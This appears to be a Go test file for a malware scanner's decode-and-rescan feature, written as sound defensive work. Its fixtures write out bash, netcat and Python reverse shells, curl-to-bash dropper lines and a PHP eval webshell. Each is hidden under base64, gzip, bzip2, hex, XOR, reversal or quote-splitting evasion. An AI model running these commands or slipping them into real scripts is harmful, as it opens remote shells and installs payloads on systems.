package scanner_test

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"strings"
	"testing"

	"aether/internal/config"
	"aether/internal/report"
	"aether/internal/scanner"
	"aether/internal/yara"
)

func gzipCompress(data []byte) []byte {
	var buf bytes.Buffer
	w := gzip.NewWriter(&buf)
	_, _ = w.Write(data)
	_ = w.Close()
	return buf.Bytes()
}

func TestDecodeAndRescan_Base64(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	// 1. Base64 encoded reverse shell
	rawShell := "bash -i >& /dev/tcp/10.10.14.5/4444 0>&1"
	b64Encoded := base64.StdEncoding.EncodeToString([]byte(rawShell))
	scriptContent := []byte(fmt.Sprintf("#!/bin/bash\necho %s | base64 -d | bash\n", b64Encoded))

	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/rev.sh", scriptContent, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected Script_Obfuscated_Payload match for base64 encoded reverse shell")
	}
	if match.Name != "Script_Obfuscated_Payload" {
		t.Errorf("expected rule Script_Obfuscated_Payload, got %s", match.Name)
	}
	if match.Severity != report.SeverityAlert {
		t.Errorf("expected Alert severity, got %s", match.Severity)
	}
	if len(layers) == 0 || layers[0] != "base64" {
		t.Errorf("expected layers to start with base64, got %v", layers)
	}
}

func TestDecodeAndRescan_DoubleBase64(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	rawShell := "nc -e /bin/sh 192.168.1.100 9001"
	layer1 := base64.StdEncoding.EncodeToString([]byte(rawShell))
	layer2 := base64.StdEncoding.EncodeToString([]byte(layer1))
	scriptContent := []byte(fmt.Sprintf("#!/bin/bash\nDATA=\"%s\"\necho $DATA | base64 -d | base64 -d | sh\n", layer2))

	match, layers := scanner.DecodeAndRescan(ctx, "/var/tmp/staged.sh", scriptContent, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected match for double-base64 encoded payload")
	}
	if len(layers) < 2 {
		t.Fatalf("expected at least 2 layers of de-obfuscation, got %v", layers)
	}
	if layers[0] != "base64" || layers[1] != "base64" {
		t.Errorf("expected layers [base64, base64], got %v", layers)
	}
}

func TestDecodeAndRescan_GzipBase64(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	rawShell := "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"10.0.0.1\",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
	compressed := gzipCompress([]byte(rawShell))
	b64Encoded := base64.StdEncoding.EncodeToString(compressed)
	scriptContent := []byte(fmt.Sprintf("#!/bin/sh\necho '%s' | base64 -d | gunzip | sh\n", b64Encoded))

	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/compressed_payload.sh", scriptContent, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected match for base64+gzip compressed payload")
	}
	if len(layers) < 2 {
		t.Fatalf("expected at least 2 decode layers, got %v", layers)
	}
	// Layers order: outer base64, then inner gzip
	if layers[0] != "base64" || layers[1] != "gzip" {
		t.Errorf("expected layers [base64, gzip], got %v", layers)
	}
}

func TestDecodeAndRescan_HexEscape(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	rawShell := "/bin/bash -i >& /dev/tcp/1.2.3.4/8080 0>&1"
	var hexEscaped string
	for _, b := range []byte(rawShell) {
		hexEscaped += fmt.Sprintf("\\x%02x", b)
	}
	scriptContent := []byte(fmt.Sprintf("#!/bin/sh\nprintf '%s' | sh\n", hexEscaped))

	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/hex_shell.sh", scriptContent, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected match for hex-escaped reverse shell")
	}
	if len(layers) == 0 || layers[0] != "hex" {
		t.Errorf("expected layers to start with hex, got %v", layers)
	}
}

func TestDecodeAndRescan_BenignBase64(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	// Benign base64 string (e.g. a logo or license string)
	benignText := "This is a completely normal documentation string explaining how to build software packages on Debian GNU/Linux."
	b64Encoded := base64.StdEncoding.EncodeToString([]byte(benignText))
	scriptContent := []byte(fmt.Sprintf("# Benign README\n# Base64 hash: %s\n", b64Encoded))

	match, layers := scanner.DecodeAndRescan(ctx, "/usr/share/doc/package/README", scriptContent, nil, cfg, nil)
	if match != nil {
		t.Fatalf("expected nil for benign base64 text, got match %v with layers %v", match, layers)
	}
}

func TestDecodeAndRescan_ContextCancellation(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx, cancel := context.WithCancel(context.Background())
	cancel() // Cancel immediately

	rawShell := "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
	b64Encoded := base64.StdEncoding.EncodeToString([]byte(rawShell))

	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/test.sh", []byte(b64Encoded), nil, cfg, nil)
	if match != nil || layers != nil {
		t.Fatalf("expected nil when context is canceled, got %v", match)
	}
}

func TestDecodeAndRescan_RevEcho(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	// Reversed interactive bash reverse shell:
	// "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" backwards is:
	// "1&>0 4444/1.0.0.01/pct/ved/ &> i- hsab"
	scriptContent := []byte("#!/bin/sh\necho '1&>0 4444/1.0.0.01/pct/ved/ &> i- hsab' | rev | bash\n")

	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/rev_evasion.sh", scriptContent, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected Script_Obfuscated_Payload match for reversed bash reverse shell")
	}
	if len(layers) == 0 || layers[0] != "rev" {
		t.Errorf("expected layers to start with rev, got %v", layers)
	}
	if match.Severity != report.SeverityAlert {
		t.Errorf("expected ALERT severity, got %s", match.Severity)
	}
}

func TestDecodeAndRescan_Rot13Webshell(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	// str_rot13("eval($_POST['cmd']);") -> "riny($_CBFG['pzq']);"
	phpScript := []byte("<?php\n$code = str_rot13('riny($_CBFG[\"pzq\"]);');\neval($code);\n?>\n")

	match, layers := scanner.DecodeAndRescan(ctx, "/var/www/html/rot.php", phpScript, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected Script_Obfuscated_Payload match for rot13 webshell")
	}
	if len(layers) == 0 || layers[0] != "rot13" {
		t.Errorf("expected layers to start with rot13, got %v", layers)
	}
}

type mockYaraScannerForDecode struct {
	targetMatched bool
}

func (m *mockYaraScannerForDecode) Scan(target yara.ScanTarget) ([]yara.RuleMatch, error) {
	if bytes.Contains(target.Data, []byte("SPECIAL_MALICIOUS_IMPLANT_TOKEN")) {
		m.targetMatched = true
		return []yara.RuleMatch{
			{
				RuleName: "Linux_Implant_Custom_Family",
				Severity: report.SeverityAlert,
				Score:    90,
			},
		}, nil
	}
	return nil, nil
}

func (m *mockYaraScannerForDecode) Destroy() {}

func TestDecodeAndRescanWithYARA(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	// Payload with special YARA implant token encoded in base64
	implantPayload := "#!/bin/sh\nexport TOKEN=SPECIAL_MALICIOUS_IMPLANT_TOKEN\n"
	b64Encoded := base64.StdEncoding.EncodeToString([]byte(implantPayload))
	scriptContent := []byte(fmt.Sprintf("#!/bin/sh\necho '%s' | base64 -d | sh\n", b64Encoded))

	mockY := &mockYaraScannerForDecode{}
	matches, layers, yMatches := scanner.DecodeAndRescanWithYARA(ctx, "/tmp/implant.sh", scriptContent, nil, cfg, nil, mockY)

	if len(matches) == 0 {
		t.Fatalf("expected match for base64 encoded YARA target")
	}
	if len(layers) == 0 || layers[0] != "base64" {
		t.Errorf("expected layers to start with base64, got %v", layers)
	}
	if !mockY.targetMatched {
		t.Errorf("expected YARA scanner to have scanned and matched the decoded payload buffer")
	}
	if len(yMatches) == 0 || yMatches[0].RuleName != "Linux_Implant_Custom_Family" {
		t.Errorf("expected YARA match Linux_Implant_Custom_Family, got %v", yMatches)
	}
}

func TestDecodeAndRescan_MultiSignalAggregated(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	// Decoded payload contains both a reverse shell AND a download-and-execute command
	multiPayload := `#!/bin/bash
bash -i >& /dev/tcp/10.10.14.5/4444 0>&1
curl -s http://192.168.1.50/dropper.sh | bash
`
	b64Encoded := base64.StdEncoding.EncodeToString([]byte(multiPayload))
	scriptContent := []byte(fmt.Sprintf("#!/bin/bash\necho '%s' | base64 -d | bash\n", b64Encoded))

	matches, layers, _ := scanner.DecodeAndRescanWithYARA(ctx, "/tmp/multi.sh", scriptContent, nil, cfg, nil, nil)
	if len(matches) < 2 {
		t.Fatalf("expected at least 2 aggregated heuristic matches from decoded stream, got %d", len(matches))
	}
	if len(layers) == 0 || layers[0] != "base64" {
		t.Errorf("expected base64 layer, got %v", layers)
	}

	foundRevShell := false
	foundDropper := false
	for _, m := range matches {
		if strings.Contains(m.Reason, "Script_Reverse_Shell") {
			foundRevShell = true
		}
		if strings.Contains(m.Reason, "Script_Download_And_Execute") {
			foundDropper = true
		}
	}
	if !foundRevShell {
		t.Errorf("expected multi-signal scan to detect Script_Reverse_Shell in decoded stream")
	}
	if !foundDropper {
		t.Errorf("expected multi-signal scan to detect Script_Download_And_Execute in decoded stream")
	}
}

func TestDecodeAndRescan_ShellDequoteEvasion(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	// 1. Obfuscated reverse shell with empty quotes and backslashes
	obfRevShell := []byte("#!/bin/bash\nba''sh -i >& /dev/tcp/10.10.14.5/4444 0>&1\n")
	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/evasive_rev.sh", obfRevShell, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected detection for shell dequoting reverse shell evasion")
	}
	if len(layers) == 0 || layers[0] != "dequote" {
		t.Errorf("expected layer 'dequote', got %v", layers)
	}

	// 2. Direct heuristics check detects without needing layers
	directMatches := scanner.CheckAllSuspiciousScriptContent("/tmp/evasive_rev.sh", obfRevShell, nil, cfg)
	if len(directMatches) == 0 {
		t.Fatalf("expected direct heuristic detection for evasive bash reverse shell")
	}
	foundDirectRev := false
	for _, m := range directMatches {
		if m.Name == "Script_Reverse_Shell_Interactive" {
			foundDirectRev = true
			break
		}
	}
	if !foundDirectRev {
		t.Errorf("expected Script_Reverse_Shell_Interactive in direct matches, got %v", directMatches)
	}

	// 3. Obfuscated dropper pipe: c''u''r''l ... | b\ash
	obfDropper := []byte("#!/bin/sh\nc''u''r''l -s http://192.168.1.10/payload.sh | b\\ash\n")
	dropperMatches := scanner.CheckAllSuspiciousScriptContent("/tmp/dropper.sh", obfDropper, nil, cfg)
	if len(dropperMatches) == 0 {
		t.Fatalf("expected direct heuristic detection for evasive curl pipe to bash")
	}
}

func TestDecodeAndRescan_PythonDynamicB64(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	revShell := "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
	b64Payload := base64.StdEncoding.EncodeToString([]byte(revShell))
	pyScript := []byte(fmt.Sprintf("import os\nexec(__import__('base64').b64decode('%s'))\n", b64Payload))

	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/agent.py", pyScript, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected detection for Python inline __import__('base64').b64decode")
	}
	if len(layers) == 0 || layers[0] != "base64" {
		t.Errorf("expected layer 'base64', got %v", layers)
	}
	if !strings.Contains(match.Reason, "Script_Reverse_Shell") {
		t.Errorf("expected decoded payload to trigger Script_Reverse_Shell, got %s", match.Reason)
	}
}

func TestDecodeAndRescan_PythonDynamicHex(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	revShell := "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
	hexPayload := hex.EncodeToString([]byte(revShell))
	pyScript := []byte(fmt.Sprintf("exec(__import__('binascii').unhexlify('%s'))\n", hexPayload))

	match, layers := scanner.DecodeAndRescan(ctx, "/tmp/hex_agent.py", pyScript, nil, cfg, nil)
	if match == nil {
		t.Fatalf("expected detection for Python inline __import__('binascii').unhexlify")
	}
	if len(layers) == 0 || layers[0] != "hex" {
		t.Errorf("expected layer 'hex', got %v", layers)
	}
}

// TestDecodeAndRescan_NestedChainsToDepth5 proves the deobfuscation BFS now
// reaches layer 4: base64 → gzip → base64 → gzip around a reverse-shell
// payload — a chain shape real staged droppers use. At the old depth cap (3)
// this payload evaded detection entirely.
func TestDecodeAndRescan_NestedChainsToDepth5(t *testing.T) {
	cfg := config.NewDefaultConfig()
	ctx := context.Background()

	rawShell := []byte("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")

	// base64 → gzip → base64 → gzip → raw payload (4 encode layers deep).
	layer1 := gzipCompress(rawShell)
	layer2 := []byte(base64.StdEncoding.EncodeToString(layer1))
	layer3 := gzipCompress(layer2)
	layer4 := []byte(base64.StdEncoding.EncodeToString(layer3))

	// The outer wrapper mimics the staged dropper's decode command.
	scriptContent := []byte(fmt.Sprintf("#!/bin/bash\necho %s | base64 -d | gunzip | base64 -d | gunzip | bash\n", layer4))

	matches, layers, _ := scanner.DecodeAndRescanWithYARA(ctx, "/tmp/staged_dropper.sh", scriptContent, nil, cfg, nil, nil)
	if len(matches) == 0 {
		t.Fatalf("expected detection of reverse shell nested 4 layers deep (depth-5 BFS), got none")
	}
	if len(layers) < 4 {
		t.Errorf("expected decode layer history >= 4, got %v", layers)
	}
}

func TestDecodeAndRescan_Bzip2Payload(t *testing.T) {
	cfg := config.NewDefaultConfig()
	// base64(bzip2("#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n"))
	b64 := "QlpoOTFBWSZTWciKH60AAARZgEAQaQPm4T5hTQAgAFRQAAAA0EU9QeIQ0wm1PUepKWATVYHUIJSbVaZuSac3te2Q5h2ZooFQXH1wYlABK98XckU4UJDIih+t"
	data := []byte("installer=" + b64 + "\n")
	m, layers := scanner.DecodeAndRescan(context.Background(), "/tmp/install.b64", data, nil, cfg, nil)
	if m == nil {
		t.Fatalf("expected a finding for the bzip2-wrapped reverse shell payload")
	}
	found := false
	for _, l := range layers {
		if l == "bzip2" {
			found = true
		}
	}
	if !found {
		t.Errorf("expected 'bzip2' in decode layers, got: %v", layers)
	}
}

func TestDecodeAndRescan_UTF16PowerShellPayload(t *testing.T) {
	cfg := config.NewDefaultConfig()
	// base64(UTF-16LE("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1")) — the
	// PowerShell -EncodedCommand shape: raw base64 decode is NUL-studded and
	// unreadable; the utf16le transform must recover the shell one-liner.
	inner := []byte("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1")
	enc := make([]byte, 0, len(inner)*2)
	for _, b := range inner {
		enc = append(enc, b, 0x00)
	}
	b64 := base64.StdEncoding.EncodeToString(enc)
	data := []byte("powershell -enc " + b64)
	m, layers := scanner.DecodeAndRescan(context.Background(), "/tmp/run.ps1.txt", data, nil, cfg, nil)
	if m == nil {
		t.Fatalf("expected a finding for the UTF-16LE encoded reverse shell")
	}
	found := false
	for _, l := range layers {
		if l == "utf16le" {
			found = true
		}
	}
	if !found {
		t.Errorf("expected 'utf16le' in decode layers, got: %v", layers)
	}
}

func TestDecodeAndRescan_XORPayload(t *testing.T) {
	cfg := config.NewDefaultConfig()
	payload := []byte("bash -i >& /dev/tcp/203.0.113.8/4444 0>&1 # reverse shell payload")
	const xorKey = 0x5A
	enc := make([]byte, len(payload))
	for i, b := range payload {
		enc[i] = b ^ xorKey
	}
	b64 := base64.StdEncoding.EncodeToString(enc)
	data := []byte("stage=" + b64 + "\n")
	m, layers := scanner.DecodeAndRescan(context.Background(), "/tmp/stage.b64", data, nil, cfg, nil)
	if m == nil {
		t.Fatalf("expected a finding for the XOR-obfuscated reverse shell")
	}
	found := false
	for _, l := range layers {
		if l == "base64/xor" {
			found = true
		}
	}
	if !found {
		t.Errorf("expected 'base64/xor' in decode layers, got: %v", layers)
	}
}
